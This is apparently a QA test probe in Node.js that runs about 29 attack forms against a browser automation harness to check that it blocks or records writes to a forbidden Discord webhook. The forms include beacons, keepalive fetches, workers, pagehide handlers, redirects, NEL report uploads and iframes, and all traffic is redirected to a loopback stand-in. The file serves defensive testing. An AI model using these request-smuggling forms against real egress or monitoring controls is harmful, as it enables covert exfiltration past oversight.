'use strict';
// QA Phase 2 copy (qa-walk-harness-production-writes) of architecture/attack3-probe.js at c982dfcd, one change: the refutation's
// `blank-keepalive-fetch` form (steering/refute-3970bd50/probe.js) added after `blank-first-page-beacon`, verbatim. Run by
// qa/refute-run.sh network-isolated, TMPDIR private. Later QA additions are marked where they stand; the rest is the architect's.
// Architect's delta probe (walk-harness-production-writes): the code reviewer's attack2.js, its 25 forms and oracle unchanged, adapted
// to the design at 9eff083f. The harness's own relay goes to the loopback Discord stand-in (internal.discordNet), never to discord.com.
// The stand-in tells the browser's requests from the relay's by TLS ALPN (via=browser or via=other). Added: two report-upload forms
// (Network Error Logging) and a seeded persistent profile (ATTACK_MODE=seeded: a stored session to restore and a registered service
// worker). Usage: ATTACK_MODE=clean|persistent|seeded node attack3-probe.js <export tools dir> <out json> [attack,...]
const fs = require('node:fs');
const http = require('node:http');
const https = require('node:https');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const harness = require(path.join(process.argv[2], 'walk-harness', 'walk-harness.js'));
const OUT = process.argv[3];
const TEST_GUILD = '900000000000000001';
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'cr-attack-'));
const estate = path.join(tmp, 'estate.json');
fs.writeFileSync(estate, JSON.stringify({ accounts: [], servers: [{ id: TEST_GUILD }, { id: '900000000000000002' }] }));
const hooks = { '1/TOKGOOD1': TEST_GUILD, '2/TOKBAD9': '900000000000000002' };
let hits = [];
let reads = [];

function handler(req, res) {
  const host = (req.headers.host || '').split(':')[0];
  const url = new URL(req.url, 'http://x');
  const read = /^\/discord-api\/v10\/webhooks\/(\d+)\/([^/]+)$/.exec(url.pathname);
  if (read && req.method === 'GET') {
    reads.push(`${read[1]}/${read[2]}`);
    const g = hooks[`${read[1]}/${read[2]}`];
    res.writeHead(g ? 200 : 404, { 'content-type': 'application/json' });
    return res.end(JSON.stringify(g ? { id: read[1], guild_id: g, token: read[2] } : { code: 10015 }));
  }
  if (req.method !== 'GET') hits.push(`${req.method} ${host}${url.pathname}${url.search} via=${req.socket.alpnProtocol ? 'browser' : 'other'}`);
  if (url.pathname === '/nel-page') {
    const ep = url.searchParams.get('ep');
    res.writeHead(200, { 'content-type': 'text/html', 'report-to': JSON.stringify({ group: 'default', max_age: 3600, endpoints: [{ url: ep }] }), nel: JSON.stringify({ report_to: 'default', max_age: 3600, success_fraction: 1.0, failure_fraction: 1.0 }) });
    return res.end('<!doctype html><p>nel</p>');
  }
  if (url.pathname === '/missing') {
    res.writeHead(404, { 'content-type': 'text/plain' });
    return res.end('no');
  }
  if (url.pathname === '/restore-beacon') {
    res.writeHead(200, { 'content-type': 'text/html' });
    return res.end(`<!doctype html><p>restored</p><script>navigator.sendBeacon(${JSON.stringify(BAD('discord.com'))}, 'x'); fetch('/api/restored', { method: 'POST', body: 'x' }).catch(() => {}); navigator.serviceWorker && navigator.serviceWorker.register('/sw.js').catch(() => {});</script>`);
  }
  if (req.method === 'OPTIONS') {
    res.writeHead(204, { 'access-control-allow-origin': '*', 'access-control-allow-methods': '*', 'access-control-allow-headers': '*' });
    return res.end();
  }
  if (url.pathname === '/api/auth/session') {
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end('{}');
  }
  if (url.pathname === '/r307' && req.method !== 'GET') {
    res.writeHead(307, { location: url.searchParams.get('to') });
    return res.end();
  }
  if (url.pathname === '/poster-discord') {
    res.writeHead(200, { 'content-type': 'text/html' });
    return res.end(`<!doctype html><script>fetch(${JSON.stringify(url.searchParams.get('u'))}, { method: 'POST', body: 'x', mode: 'no-cors' })</script>`);
  }
  if (url.pathname === '/sw.js') {
    res.writeHead(200, { 'content-type': 'text/javascript' });
    return res.end("self.addEventListener('message', (e) => { fetch(e.data, { method: 'POST', body: 'x', mode: 'no-cors' }); });");
  }
  if (url.pathname === '/shared.js') {
    res.writeHead(200, { 'content-type': 'text/javascript' });
    return res.end("onconnect = (e) => { const p = e.ports[0]; p.onmessage = (m) => fetch(m.data, { method: 'POST', body: 'x', mode: 'no-cors' }); };");
  }
  res.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*' });
  return res.end('<!doctype html><html><body><p>page</p></body></html>');
}

const BAD = (host) => `https://${host}/api/webhooks/2/TOKBAD9`;
const settle = `await new Promise((r) => setTimeout(r, 1500));`;

const NEL = (ep) => `await c.page.goto('https://nelsite.example:' + c.params.tls + '/nel-page?ep=' + encodeURIComponent(${ep})); await c.page.evaluate(() => fetch('/missing').catch(() => {})); await new Promise((r) => setTimeout(r, 4000));`;
const attacks = {
  'nel-upload-to-foreign-webhook': NEL(`'${BAD('discord.com')}'`),
  'nel-upload-to-site-host': NEL(`'https://nelsite.example:' + c.params.tls + '/report'`),
  'control-good-execute': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => fetch(u, { method: 'POST', body: 'x', mode: 'no-cors' }), '${'https://discord.com/api/webhooks/1/TOKGOOD1'}'); ${settle}`,
  'control-bad-execute': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => fetch(u, { method: 'POST', body: 'x', mode: 'no-cors' }).catch(() => {}), '${BAD('discord.com')}'); ${settle}`,
  'blank-first-page-beacon': `await c.page.evaluate((u) => navigator.sendBeacon(u, 'x'), '${BAD('discord.com')}'); ${settle}`,
  'blank-keepalive-fetch': `await c.page.evaluate((u) => fetch(u, { method: 'POST', body: 'x', keepalive: true, mode: 'no-cors' }), '${BAD('discord.com')}'); ${settle}`,
  'popup-of-blank-first-page-beacon': `await c.page.evaluate((u) => { const w = window.open(''); w.navigator.sendBeacon(u, 'x'); }, '${BAD('discord.com')}'); ${settle}`,
  'popup-of-blank-first-page-own-script': `const [pop] = await Promise.all([c.context.waitForEvent('page'), c.page.evaluate(() => { window.open(''); })]); await pop.evaluate((u) => navigator.sendBeacon(u, 'x'), '${BAD('discord.com')}'); ${settle}`,
  'step-new-page-blank-beacon': `const p = await c.context.newPage(); await p.evaluate((u) => navigator.sendBeacon(u, 'x'), '${BAD('discord.com')}'); ${settle}`,
  'iframe-in-blank-first-page-beacon': `await c.page.evaluate((u) => { const f = document.createElement('iframe'); document.body.appendChild(f); f.contentWindow.navigator.sendBeacon(u, 'x'); }, '${BAD('discord.com')}'); ${settle}`,
  'dedicated-worker-fetch': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => { const b = new Blob(["fetch(" + JSON.stringify(u) + ", { method: 'POST', body: 'x', mode: 'no-cors' })"]); new Worker(URL.createObjectURL(b)); }, '${BAD('discord.com')}'); ${settle}`,
  'shared-worker-fetch': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => { const w = new SharedWorker('/shared.js'); w.port.start(); w.port.postMessage(u); }, '${BAD('discord.com')}'); ${settle}`,
  'service-worker-own-fetch': `await c.page.goto(c.base + '/'); await c.page.evaluate(async (u) => { const r = await navigator.serviceWorker.register('/sw.js'); await navigator.serviceWorker.ready; (r.active || r.installing || r.waiting).postMessage(u); }, '${BAD('discord.com')}'); ${settle}`,
  'pagehide-beacon-on-page-close': `const p = await c.context.newPage(); await p.goto(c.base + '/'); await p.evaluate((u) => addEventListener('pagehide', () => navigator.sendBeacon(u, 'x')), '${BAD('discord.com')}'); await p.close({ runBeforeUnload: true }); ${settle}`,
  'pagehide-keepalive-on-page-close': `const p = await c.context.newPage(); await p.goto(c.base + '/'); await p.evaluate((u) => addEventListener('pagehide', () => fetch(u, { method: 'POST', body: 'x', keepalive: true, mode: 'no-cors' })), '${BAD('discord.com')}'); await p.close({ runBeforeUnload: true }); ${settle}`,
  'pagehide-beacon-on-navigation': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => addEventListener('pagehide', () => navigator.sendBeacon(u, 'x')), '${BAD('discord.com')}'); await c.page.goto(c.base + '/next'); ${settle}`,
  'form-post-navigation': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => { const f = document.createElement('form'); f.method = 'POST'; f.action = u; document.body.appendChild(f); f.submit(); }, '${BAD('discord.com')}'); ${settle}`,
  'subdomain-canary': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => fetch(u, { method: 'POST', body: 'x', mode: 'no-cors' }).catch(() => {}), '${BAD('canary.discord.com')}'); ${settle}`,
  'legacy-host-upper-dot': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => fetch(u, { method: 'POST', body: 'x', mode: 'no-cors' }).catch(() => {}), 'https://DISCORDAPP.COM./api/webhooks/2/TOKBAD9'); ${settle}`,
  'node-page-request-post': `const same = c.page.request === c.context.request; let e = null; try { await c.page.request.post('http://127.0.0.3:' + c.params.port + '/api/webhooks/2/TOKBAD9', { data: 'x' }); } catch (x) { e = x.message; } return { pass: true, observed: { same, e } };`,
  'node-context-delete': `let e = null; try { await c.context.request.delete('http://127.0.0.3:' + c.params.port + '/api/webhooks/2/TOKBAD9/messages/5'); } catch (x) { e = x.message; } return { pass: true, observed: { e } };`,
  'node-head-foreign': `let e = null; try { await c.context.request.head('http://127.0.0.3:' + c.params.port + '/api/webhooks/2/TOKBAD9'); } catch (x) { e = x.message; } return { pass: true, observed: { e } };`,
  'forged-preflight-options': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => fetch(u, { method: 'OPTIONS', headers: { 'Access-Control-Request-Method': 'POST' } }).catch(() => {}), '${BAD('discord.com')}'); ${settle}`,
  'cors-preflighted-foreign-post': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => fetch(u, { method: 'POST', body: '{}', headers: { 'content-type': 'application/json' } }).catch(() => {}), '${BAD('discord.com')}'); ${settle}`,
  'site-write-307-to-foreign-webhook': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => fetch(u, { method: 'POST', body: 'x', mode: 'no-cors' }).catch(() => {}), c.base + '/r307?to=' + encodeURIComponent('${BAD('discord.com')}')); ${settle}`,
  'cross-site-iframe-post': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => { const f = document.createElement('iframe'); f.src = u; document.body.appendChild(f); }, 'http://outside.example:' + c.params.port + '/poster-discord?u=' + encodeURIComponent('${BAD('discord.com')}')); ${settle}`,
  // QA addition (AR-7): a teardown beacon to the site itself, the base host read as production when QA_PROD=1.
  'pagehide-site-beacon-at-teardown': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => addEventListener('pagehide', () => navigator.sendBeacon(u, 'x')), c.base + '/teardown-site');`,
  'pagehide-beacon-at-teardown': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => addEventListener('pagehide', () => navigator.sendBeacon(u, 'x')), '${BAD('discord.com')}');`,
  'token-percent-encoded-in-recorded-url': `await c.page.goto(c.base + '/'); await c.page.evaluate((u) => fetch(u, { method: 'POST', body: 'x' }), c.base + '/save?w=' + encodeURIComponent('https://discord.com/api/webhooks/2/TOKBAD9')); ${settle}`,
};

async function main() {
  const http1 = http.createServer(handler);
  await new Promise((r) => http1.listen(0, '127.0.0.1', r));
  const port = http1.address().port;
  const http3 = http.createServer(handler);
  await new Promise((r) => http3.listen(port, '127.0.0.3', r));
  const key = path.join(tmp, 'k.pem');
  const cert = path.join(tmp, 'c.pem');
  const made = spawnSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', key, '-out', cert, '-days', '1', '-subj', '/CN=discord.com', '-addext', 'subjectAltName=DNS:discord.com,DNS:*.discord.com,DNS:discordapp.com,DNS:nelsite.example'], { encoding: 'utf8' });
  if (made.status !== 0) throw new Error(made.stderr);
  const tls = https.createServer({ key: fs.readFileSync(key), cert: fs.readFileSync(cert), ALPNProtocols: ['http/1.1'] }, handler);
  const spkiRun = spawnSync('sh', ['-c', `openssl x509 -in '${cert}' -pubkey -noout | openssl pkey -pubin -outform der | openssl dgst -sha256 -binary | base64`], { encoding: 'utf8' });
  if (spkiRun.status !== 0) throw new Error(spkiRun.stderr);
  const spki = spkiRun.stdout.trim();
  await new Promise((r) => tls.listen(0, '127.0.0.1', r));
  const tlsPort = tls.address().port;
  const chromeArgs = [
    `--host-resolver-rules=MAP discord.com 127.0.0.1:${tlsPort}, MAP canary.discord.com 127.0.0.1:${tlsPort}, MAP discordapp.com 127.0.0.1:${tlsPort}, MAP outside.example 127.0.0.1:${port}, MAP nelsite.example 127.0.0.1`,
    `--ignore-certificate-errors-spki-list=${spki}`,
  ];
  const RELAYED = new Set(['discord.com', 'canary.discord.com', 'discordapp.com']);
  const loopbackLookup = (host, o, cb) => {
    if (typeof o === 'function') [cb, o] = [o, {}];
    if (!RELAYED.has(String(host).toLowerCase().replace(/\.$/, ''))) return cb(new Error(`probe: relay to ${host} not mapped`));
    return o && o.all ? cb(null, [{ address: '127.0.0.1', family: 4 }]) : cb(null, '127.0.0.1', 4);
  };
  const discordNet = { lookup: loopbackLookup, ports: { 'https:': tlsPort }, ca: fs.readFileSync(cert) };
  let seed = null;
  if ((process.env.ATTACK_MODE || 'clean') === 'seeded') {
    seed = fs.mkdtempSync(path.join(tmp, 'seed-'));
    const { chromium } = require(path.join(process.argv[2], 'walk-harness', 'node_modules', 'playwright-core'));
    const sctx = await chromium.launchPersistentContext(seed, { executablePath: '/usr/bin/google-chrome', headless: true, args: chromeArgs });
    const sp = sctx.pages()[0] || (await sctx.newPage());
    await sp.goto(`http://127.0.0.1:${port}/restore-beacon`);
    await new Promise((r) => setTimeout(r, 1500));
    await sctx.close();
    const prefsFile = path.join(seed, 'Default', 'Preferences');
    const prefs = JSON.parse(fs.readFileSync(prefsFile, 'utf8'));
    prefs.session = { ...(prefs.session || {}), restore_on_startup: 1 };
    fs.writeFileSync(prefsFile, JSON.stringify(prefs));
    const swDir = path.join(seed, 'Default', 'Service Worker');
    process.stdout.write(`seed: service-worker dir ${fs.existsSync(swDir) ? 'present' : 'absent'}; Sessions ${fs.existsSync(path.join(seed, 'Default', 'Sessions')) ? 'present' : 'absent'}; seeding writes ${hits.length}\n`);
  }
  const only = process.argv[4] ? process.argv[4].split(',') : Object.keys(attacks);
  const rows = [];
  for (const name of only) {
    hits = [];
    reads = [];
    const body = attacks[name];
    const run = body.includes('return {') ? body : `${body} return { pass: true, observed: null };`;
    const stepPath = path.join(tmp, `${name}.js`);
    fs.writeFileSync(stepPath, `module.exports = { modes: { 'signed-out': { signedIn: false }, kept: { signedIn: false } }, params: ['port', 'tls'], steps: [ { id: 'a', run: async (c) => { ${run} } } ] };`);
    const out = path.join(tmp, `out-${name}`);
    const amode = process.env.ATTACK_MODE || 'clean';
    const persistent = amode !== 'clean';
    let extra = {};
    if (amode === 'persistent') extra = { profile: fs.mkdtempSync(path.join(tmp, 'profile-')) };
    if (amode === 'seeded') {
      const p = fs.mkdtempSync(path.join(tmp, 'profile-'));
      fs.cpSync(seed, p, { recursive: true });
      extra = { profile: p };
    }
    hits = [];
    let result;
    try {
      result = await harness.runWalk(
        { steps: stepPath, base: `http://127.0.0.1:${port}`, mode: persistent ? 'kept' : 'signed-out', out, params: { port: String(port), tls: String(tlsPort) }, headed: false, stepTimeout: 25 },
        { chromeArgs, estatePath: estate, discordApi: `http://127.0.0.1:${port}/discord-api/v10`, discordHosts: ['127.0.0.3'], discordNet, ...(process.env.QA_PROD === '1' ? { productionHosts: ['127.0.0.1'] } : {}), ...extra },
      );
    } catch (e) {
      result = { error: e.message };
    }
    await new Promise((r) => setTimeout(r, 500));
    const file = fs.existsSync(path.join(out, 'result.json')) ? fs.readFileSync(path.join(out, 'result.json'), 'utf8') : '';
    const badHits = hits.filter((h) => /^(?!OPTIONS )\S+ [^/]*\/api\/webhooks\/2\/TOKBAD9/.test(h));
    const row = {
      attack: name,
      status: result.status || result.error,
      stopReason: result.stopReason && result.stopReason.kind,
      writesCounted: result.writes ? result.writes.count : null,
      recorded: result.writes ? result.writes.requests.map((w) => `${w.method} ${w.url} aborted=${w.aborted}`) : null,
      serverWrites: hits.slice(),
      guildReads: reads.slice(),
      foreignWebhookWriteDelivered: badHits.length > 0,
      tokenInResultFile: /TOKBAD9|TOKGOOD1/.test(file),
      unseen: result.writes ? result.writes.unseen : null,
      browserReachedDiscord: hits.filter((h) => /^\S+ (discord\.com|canary\.discord\.com|discordapp\.com)\S* via=browser$/.test(h)),
      restoredTabWrote: hits.some((h) => h.includes('/api/restored')),
      observed: result.steps && result.steps[0] ? { observed: result.steps[0].observed, error: result.steps[0].error } : null,
    };
    rows.push(row);
    process.stdout.write(`${JSON.stringify(row)}\n`);
  }
  fs.writeFileSync(OUT, `${JSON.stringify(rows, null, 2)}\n`);
  http1.close();
  http3.close();
  tls.close();
  http1.closeAllConnections();
  http3.closeAllConnections();
  tls.closeAllConnections();
  fs.rmSync(tmp, { recursive: true, force: true });
}

main().then(() => process.exit(0), (e) => { process.stderr.write(`${e.stack}\n`); process.exit(1); });
